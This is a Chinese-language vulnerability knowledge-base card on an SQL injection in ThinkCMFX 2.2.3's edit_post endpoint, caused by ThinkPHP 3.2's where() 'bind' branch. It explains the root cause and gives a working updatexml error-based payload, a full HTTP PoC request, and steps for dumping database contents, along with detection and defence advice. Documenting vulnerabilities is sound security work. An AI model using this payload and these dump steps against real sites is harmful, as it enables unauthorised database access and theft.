---
id: web-generic-sqli-thinkcmfx-edit-post-bind-updatexml-injection
title: ThinkCMFX 2.2.3 前台文章编辑 edit_post SQL 注入：post[id][0]=bind 经 ThinkPHP 3.2 where 数组 bind 分支把 updatexml 带进 UPDATE 的 WHERE
type: scenario
domain: web
path: web/generic/sqli
technique: thinkcmfx-edit-post-bind-array-updatexml-injection
affected_versions: ThinkCMFX 2.2.3
tags:
- php
- thinkcmf
- thinkphp
- sql-injection
- bind
- update
- error-based
- updatexml
- array-parameter
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1388
  verified_at: '2026-12-19T13:37:17+08:00'
  notes: 已对照原文 content.md 与图 02/03 核对：edit_post 源码(check_login、I("post.post")、where(array('id'=>$article['id'],...))->save)与原文截图一致；post[id][0]=bind / post[id][1]=0 and (updatexml...) 与图 02 Burp 请求参数及 1105 XPATH syntax error '~root@localhost~'、UPDATE cmf_posts 报错 SQL 一致；ThinkPHP 3.2 bind 分支与 strtr 占位符机理与既有框架级卡一致；属同根因不同应用入口，非同一利用链；affected_versions 2.2.3 有文章依据。
url: /docs/web/generic/sqli/web-generic-sqli-thinkcmfx-edit-post-bind-updatexml-injection/
draft: false
kb_aliases:
- ThinkCMFX edit_post 注入
- post[id][0]=bind
- ThinkCMFX 2.2.3 SQL注入
- ArticleController edit_post bind
- cmf_posts updatexml 注入
- ThinkPHP bind 注入前台入口
---

## 一句话结论

ThinkCMFX 2.2.3 前台文章编辑接口 `index.php?g=Portal&m=Article&a=edit_post` 把 `I("post.post")` 整个数组交给 `where(array('id'=>$article['id'],'post_author'=>...))->save($article)`；ThinkPHP 3.2 `where()` 数组支持 `字段 => ['bind', '<编号+SQL片段>']`，POST `post[id][0]=bind`、`post[id][1]=0 and (updatexml(1,concat(0x7e,(select user()),0x7e),1))` 就经 `parseWhereItem()` 的 bind 分支原样拼成 `id = :0 and (updatexml(...))`，`execute()` 的 `strtr` 只替换 `:0` 占位符，注入片段留在 UPDATE 的 WHERE 里，页面回显 `XPATH syntax error: '~root@localhost~'`（报错注入）。

## 原理

- **入口代码**（`application/Portal/Controller/ArticleController.class.php` 的 `edit_post()`）：

```php
public function edit_post(){
    if(IS_POST){
        $this->check_login();
        $posts_model=M('Posts');
        ...
        $_POST['post']['post_modified']=date("Y-m-d H:i:s",time());
        $article=I("post.post");
        $article['smeta']=json_encode($_POST['smeta']);
        $article['post_content']=safe_html(htmlspecialchars_decode($article['post_content']));
        if ($posts_model->field('id,post_author,post_content,post_title,post_modified,smeta')->create($article)!==false) {
            $result=$posts_model->where(array('id'=>$article['id'],'post_author'=>sp_get_current_userid()))->save($article);
            ...
```

- **用户可控数组直入 where**：`I("post.post")` 取 `$_POST['post']` 整个数组，`post[id]` 可以是数组 `['bind', '0 and (updatexml(...))']`；`$article['id']` 随之变成数组并进入 `where(array('id'=>...))` 的 `id` 条件。
- **ThinkPHP 3.2 bind 分支**：`parseWhereItem()` 里 `elseif ('bind' == $exp) { $whereStr .= $key . ' = :' . $val[1]; }`——`$val[1]` 被当作“绑定参数名”直接拼接，不转义；`0 and (updatexml(...))` 于是拼成 `id = :0 and (updatexml(...))`。
- **strtr 占位符替换**：`execute()` 用 `strtr` 把 `:编号` 替换为绑定值（`save($article)` 的 SET 字段值，如 `post_title` 的转义值），只替换占位符本身，`and (updatexml(...))` 片段原样保留，最终 SQL 形如：

```sql
UPDATE `cmf_posts` SET `post_title`='aaa',`post_modified`='2018-12-06 21:01:56',`smeta`='{"thumb":""}',`post_content`=''
WHERE `id` = 'aaa' and (updatexml(1,concat(0x7e,(select user()),0x7e),1)) AND `post_author` = '3'
```

- **报错回显**：`updatexml()` 的 XPath 语法错误把 `~root@localhost~` 带进响应（HTTP 404 + `1105:XPATH syntax error: '~root@localhost~'`），无需回显位即可读 `user()`、`database()` 等。
- **为什么成立**：根因是 ThinkPHP 3.2 的 `where()` 数组表达式允许 `['bind', ...]` 且 `bind` 分支不做校验；ThinkCMFX 2.2.3 的 `edit_post` 把请求数组原样传给 `where()->save()`，并且前台登录用户（`check_login()`）即可到达该接口，构成现实入口。
- **占位符编号**：`:0`/`:1` 的编号取决于 `save($article)` 里 SET 字段的顺序，`$val[1]` 需以该编号开头（文章实测用 `0 and ...`，因 `cmf_posts` 首列绑定值即 `post_title`）。

## 触发条件

- 目标为 ThinkCMFX 2.2.3。
- 拥有前台用户登录态（`edit_post` 内先 `$this->check_login()`），可 POST 到 `index.php?g=Portal&m=Article&a=edit_post`。
- ThinkPHP 3.2 的 `I()` 允许数组（`post[id][0]=bind` 形式）进入 `where()` 数组；版本未含 3.2.5 对 `bind` 关键字的 `think_filter` 过滤。
- MySQL 且错误回显开启（示例用 `updatexml` 报错注入）；关闭时可换 `extractvalue`、时间盲注或布尔条件。

## 利用步骤

1. 注册/登录前台用户，抓取文章编辑提交请求 `g=Portal&m=Article&a=edit_post`，确认参数以 `post[post_title]`、`post[content]` 等数组形式提交。
2. 构造 `bind` 数组：`post[id][0]=bind`、`post[id][1]=0 and (updatexml(1,concat(0x7e,(select user()),0x7e),1))`；同时带上 `term`、`post[post_title]`、`post_title` 等正常字段让 `create($article)` 通过、`save()` 有 SET 绑定值可替换 `:0`（文章实测 `post[post_title]=aaa` 在 SQL 中显示为 `id = 'aaa'`）。
3. 发送 POST，观察响应中的 `XPATH syntax error: '~root@localhost~'` 与打印出的 UPDATE 语句确认注入。
4. 把 `updatexml` 的查询换成 `database()`、`@@version`、`(select group_concat(table_name) from information_schema.tables where table_schema=database())` 等拖库；报错关闭时改 `sleep()` 盲注或布尔判断。
5. 若编号不匹配（报语法错误/未回显），按 SQL 报错里显示的 `= :N` 与 SET 字段顺序调整 `post[id][1]` 开头的数字。

## PoC

```http
POST /index.php?g=Portal&m=Article&a=edit_post HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: <前台用户会话>

term=123&post[post_title]=aaa&post_title=123&post[id][0]=bind&post[id][1]=0+and+(updatexml(1,concat(0x7e,(select+user()),0x7e),1))
```

（`+` 为 URL 编码空格；实际发送时对 `[`、`]`、空格等做 URL 编码。）

响应中的 SQL 语句（原文截图）：

```text
1105:XPATH syntax error: '~root@localhost~' [ SQL语句 ] : UPDATE `cmf_posts` SET `post_title`='aaa',`post_modified`='2018-12-06 21:01:56',`smeta`='{"thumb":""}',`post_content`='' WHERE `id` = 'aaa' and (updatexml(1,concat(0x7e,(select user()),0x7e),1)) AND `post_author` = '3'
```

## 变体与关联

- 框架级原理卡：[[web-generic-sqli-thinkphp32-update-bind-placeholder-strtr-injection]]（ThinkPHP 3.2.3 `parseWhereItem` bind 分支 + `execute()` `strtr` 占位符替换的通用原理，含 `id[]=bind` 表单与 `id[0]=bind&id[1]=...` 变体）。
- 变体：`post[id][1]` 换成 `1 and ...` 或其它编号以匹配不同 SET 字段顺序；无回显时把 `updatexml` 换成 `extractvalue`/`sleep(5)`/布尔条件。
- 关联：[[web-generic-sqli-thinkphp-where-exp-array-injection]]（同族 ThinkPHP 数组条件注入的另一表达式 `exp`/`bind`/`_string` 变体）。
- 边界：ThinkPHP 3.2.5+ 的 `think_filter` 会在 `bind` 后补空格使 `== 'bind'` 失效；应用层对数组参数做类型校验或使用参数绑定时该入口失效。

## 检测与防御

- **代码层**：`edit_post` 对 `I('post.post')` 的 `id` 等字段做 `intval`/白名单，禁止数组进入 `where()`；框架升级至 ThinkPHP 3.2.5+ 或修复 `parseWhereItem()` 的 bind 分支（只允许纯数字占位符）。
- **检测**：请求体出现 `[0]=bind`、`[1]=0 and`、`updatexml`/`extractvalue`/`sleep` 与 SQL 函数组合；SQL 日志出现 `= :数字` 后紧跟 `and`/`or`；`edit_post` 接口短时间大量报错。
- **加固**：关闭详细 SQL 报错回显；数据库账号最小权限；WAF 对 `bind` 数组与 SQL 函数组合告警（仅缓解，仍需代码修复）。
